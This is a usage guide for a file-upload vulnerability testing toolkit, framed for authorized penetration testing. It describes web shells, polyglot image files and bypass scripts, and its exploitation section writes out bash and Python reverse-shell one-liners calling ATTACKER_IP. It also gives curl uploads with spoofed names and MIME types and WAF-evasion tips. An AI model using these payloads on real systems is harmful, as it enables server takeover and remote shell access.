# File Upload Vulnerability Assessment - Usage Guide

## Table of Contents
1. [Getting Started](#getting-started)
2. [Project Structure](#project-structure)
3. [Payloads](#payloads)
4. [Testing Tools](#testing-tools)
5. [Testing Workflow](#testing-workflow)
6. [Reporting](#reporting)
7. [Legal & Ethical Considerations](#legal--ethical-considerations)

---

## Getting Started

### Prerequisites
- Python 3.8 or higher
- Linux environment (or WSL on Windows)
- Basic understanding of web application security
- Authorization to test the target application

### Installation

1. **Navigate to the project directory**:
```bash
cd "File Upload Vulnerability Assessment"
```

2. **Install Python dependencies**:
```bash
cd tests
pip install -r requirements.txt
```

3. **Make scripts executable** (Linux/Mac):
```bash
chmod +x scripts/*.sh
chmod +x payloads/reverse_shells/*.sh
```

---

## Project Structure

```
File Upload Vulnerability Assessment/
├── payloads/
│   ├── webshells/          # Web shell payloads
│   │   ├── php/           # PHP shells (simple, advanced, bypass variants)
│   │   ├── jsp/           # Java Server Pages shells
│   │   └── aspx/          # ASP.NET shells
│   ├── polyglots/         # Polyglot files (image + code)
│   └── reverse_shells/     # Reverse shell payloads
├── tests/
│   ├── upload_tests.py    # Automated testing tool
│   ├── interactive_tester.py  # Interactive testing interface
│   └── requirements.txt   # Python dependencies
├── results/               # Test results and findings
│   └── screenshots/       # Evidence screenshots
├── reports/
│   └── templates/         # Report templates
├── docs/                  # Documentation
│   ├── bypass_techniques.md
│   ├── usage_guide.md
│   └── risk_analysis.md
└── scripts/               # Automation scripts
```

---

## Payloads

### Web Shells

#### PHP Web Shells
Located in `payloads/webshells/php/`:

1. **simple_shell.php**
   - Basic command execution
   - Usage: `http://target/shell.php?cmd=whoami`

2. **advanced_shell.php**
   - Full-featured web shell with GUI
   - Features: Command execution, file upload, system info, reverse shell generator
   - Usage: Access via browser, use web interface

3. **Bypass Variants**:
   - `shell.php.jpg` - Double extension
   - `shell.phtml` - Alternative PHP extension
   - `shell_nullbyte.php%00.jpg` - Null byte injection

#### JSP Web Shell
- `payloads/webshells/jsp/shell.jsp`
- For Java web applications (Tomcat, JBoss, etc.)

#### ASPX Web Shell
- `payloads/webshells/aspx/shell.aspx`
- For ASP.NET applications (IIS)

### Polyglot Files
Located in `payloads/polyglots/`:

Files that appear as valid images but contain executable code:
- `gif_php_polyglot.php` - GIF + PHP
- `jpeg_php_polyglot.php` - JPEG + PHP
- `png_php_polyglot.php` - PNG + PHP

**Generate custom polyglots**:
```bash
cd payloads/polyglots
python3 polyglot_generator.py
```

### Reverse Shells
Located in `payloads/reverse_shells/`:

1. **Python Reverse Shell**:
```bash
python3 reverse_shell.py <ATTACKER_IP> <PORT>
```

2. **Bash Reverse Shell**:
```bash
bash reverse_shell.sh <ATTACKER_IP> <PORT>
```

3. **One-liners**: See `oneliners.txt` for various language-specific reverse shells

---

## Testing Tools

### 1. Automated Testing Tool

**File**: `tests/upload_tests.py`

**Features**:
- Comprehensive automated testing
- Tests 8+ bypass techniques
- JSON result logging
- Color-coded output

**Usage**:
```bash
cd tests

# Basic usage
python3 upload_tests.py -u http://target.com/upload.php -f ../payloads/webshells/php/simple_shell.php

# With polyglot testing
python3 upload_tests.py -u http://target.com/upload.php \
  -f ../payloads/webshells/php/simple_shell.php \
  -p ../payloads/polyglots/gif_php_polyglot.php

# Custom parameter name
python3 upload_tests.py -u http://target.com/upload.php \
  -f ../payloads/webshells/php/simple_shell.php \
  --param upload_file

# Custom output directory
python3 upload_tests.py -u http://target.com/upload.php \
  -f ../payloads/webshells/php/simple_shell.php \
  -o /path/to/results
```

**Tests Performed**:
1. Direct upload with original extension
2. Double extension bypass (.php.jpg)
3. Case manipulation (.PHP, .PhP)
4. Alternative extensions (.phtml, .php3, etc.)
5. Null byte injection (.php%00.jpg)
6. MIME type bypass
7. Polyglot file upload
8. .htaccess upload

### 2. Interactive Testing Tool

**File**: `tests/interactive_tester.py`

**Features**:
- Menu-driven interface
- Manual control over each test
- Real-time feedback

**Usage**:
```bash
cd tests
python3 interactive_tester.py
```

Follow the prompts to:
1. Enter target URL
2. Select payload file
3. Choose tests to run
4. View results

---

## Testing Workflow

### Phase 1: Reconnaissance

1. **Identify Upload Functionality**
   - Locate file upload forms
   - Check for file type restrictions (client-side)
   - Test file size limits

2. **Analyze Validation**
   - View page source for JavaScript validation
   - Check for client-side restrictions
   - Identify upload parameter names

### Phase 2: Testing

#### Option A: Automated Testing
```bash
cd tests
python3 upload_tests.py -u http://target.com/upload.php \
  -f ../payloads/webshells/php/simple_shell.php \
  -p ../payloads/polyglots/gif_php_polyglot.php
```

#### Option B: Manual Testing
```bash
cd tests
python3 interactive_tester.py
```

#### Option C: Using cURL
```bash
# Direct upload
curl -X POST -F "file=@../payloads/webshells/php/simple_shell.php" \
  http://target.com/upload.php

# With custom filename
curl -X POST -F "file=@../payloads/webshells/php/simple_shell.php;filename=shell.php.jpg" \
  http://target.com/upload.php

# With MIME type
curl -X POST -F "file=@../payloads/webshells/php/simple_shell.php;type=image/jpeg" \
  http://target.com/upload.php
```

### Phase 3: Exploitation

1. **Locate Uploaded File**
   - Check response for upload path
   - Try common upload directories:
     - `/uploads/`
     - `/files/`
     - `/media/`
     - `/user_uploads/`

2. **Access Web Shell**
   ```bash
   # For simple shell
   http://target.com/uploads/shell.php?cmd=whoami
   
   # For advanced shell
   http://target.com/uploads/advanced_shell.php
   ```

3. **Establish Reverse Shell**
   
   On attacker machine:
   ```bash
   # Start listener
   nc -lvnp 4444
   ```
   
   Via web shell:
   ```bash
   # Bash reverse shell
   bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1
   
   # Python reverse shell
   python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("ATTACKER_IP",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"]);'
   ```

### Phase 4: Documentation

1. **Take Screenshots**
   - Upload form
   - Successful bypass
   - Code execution proof
   - System information

   Save to `results/screenshots/`

2. **Save Evidence**
   - HTTP requests/responses
   - Upload URLs
   - Executed commands
   - System output

3. **Generate Report**
   - Use templates in `reports/templates/`
   - Document all findings
   - Include risk ratings
   - Provide remediation steps

---

## Reporting

### Screenshot Naming Convention
```
results/screenshots/
├── 01_upload_form.png
├── 02_upload_request.png
├── 03_successful_upload.png
├── 04_file_location.png
├── 05_code_execution.png
└── 06_system_info.png
```

### Report Components

1. **Executive Summary**
   - Brief overview
   - Risk level
   - Business impact

2. **Technical Details**
   - Vulnerability description
   - Steps to reproduce
   - Proof of concept

3. **Evidence**
   - Screenshots
   - Request/response data
   - Command output

4. **Risk Assessment**
   - Severity rating
   - Exploitability
   - Impact analysis

5. **Remediation**
   - Recommendations
   - Secure code examples
   - Best practices

---

## Common Issues & Troubleshooting

### Issue 1: Upload Rejected
**Solutions**:
- Try different bypass techniques
- Check if client-side validation can be bypassed
- Test with polyglot files
- Try .htaccess upload first

### Issue 2: File Uploaded but Not Accessible
**Solutions**:
- Check different upload paths
- Try directory traversal: `../../../uploads/shell.php`
- Look for pattern in other file URLs
- Check for random filename generation

### Issue 3: File Uploaded but Not Executing
**Solutions**:
- File may not be in executable directory
- Try .htaccess upload to enable execution
- Check if file extension is associated with handler
- Try accessing with different extensions

### Issue 4: WAF/IDS Detection
**Solutions**:
- Obfuscate payloads
- Use encoding (base64, hex)
- Split requests
- Add delays between attempts
- Use legitimate files with embedded payloads

---

## Best Practices

### Do's ✅
- Always get written authorization
- Document everything
- Test in isolated environments first
- Use VPN/proxy for anonymity
- Clean up after testing
- Report findings professionally

### Don'ts ❌
- Never test without permission
- Don't damage systems
- Don't access sensitive data unnecessarily
- Don't leave backdoors
- Don't share findings publicly without authorization
- Don't exceed scope of engagement

---

## Legal & Ethical Considerations

### Authorization Required
- Written permission from system owner
- Clearly defined scope
- Rules of engagement
- Non-disclosure agreement
- Liability limitations

### Responsible Disclosure
1. Report findings to organization
2. Allow time for remediation
3. Don't publicly disclose before patch
4. Follow coordinated disclosure timeline
5. Document communication

### Legal Risks
- Unauthorized access is illegal (CFAA, Computer Misuse Act, etc.)
- Could face criminal prosecution
- Civil liability for damages
- Professional consequences

---

## Additional Resources

### Learning Resources
- OWASP Testing Guide
- PortSwigger Web Security Academy
- HackTheBox / TryHackMe
- Bug Bounty Platforms (HackerOne, Bugcrowd)

### Tools
- Burp Suite - Intercept and modify requests
- OWASP ZAP - Security scanner
- Nikto - Web server scanner
- Gobuster - Directory brute forcing

### References
- [OWASP File Upload](https://owasp.org/www-community/vulnerabilities/Unrestricted_File_Upload)
- [CWE-434](https://cwe.mitre.org/data/definitions/434.html)
- [PortSwigger File Upload](https://portswigger.net/web-security/file-upload)

---

## Support & Contribution

For questions or improvements:
1. Document your findings
2. Create detailed reproduction steps
3. Submit improvements to documentation
4. Share new bypass techniques (responsibly)

---

**⚠️ LEGAL DISCLAIMER**: This tool is for authorized security testing only. Unauthorized use against systems you don't own or have permission to test is illegal and unethical.
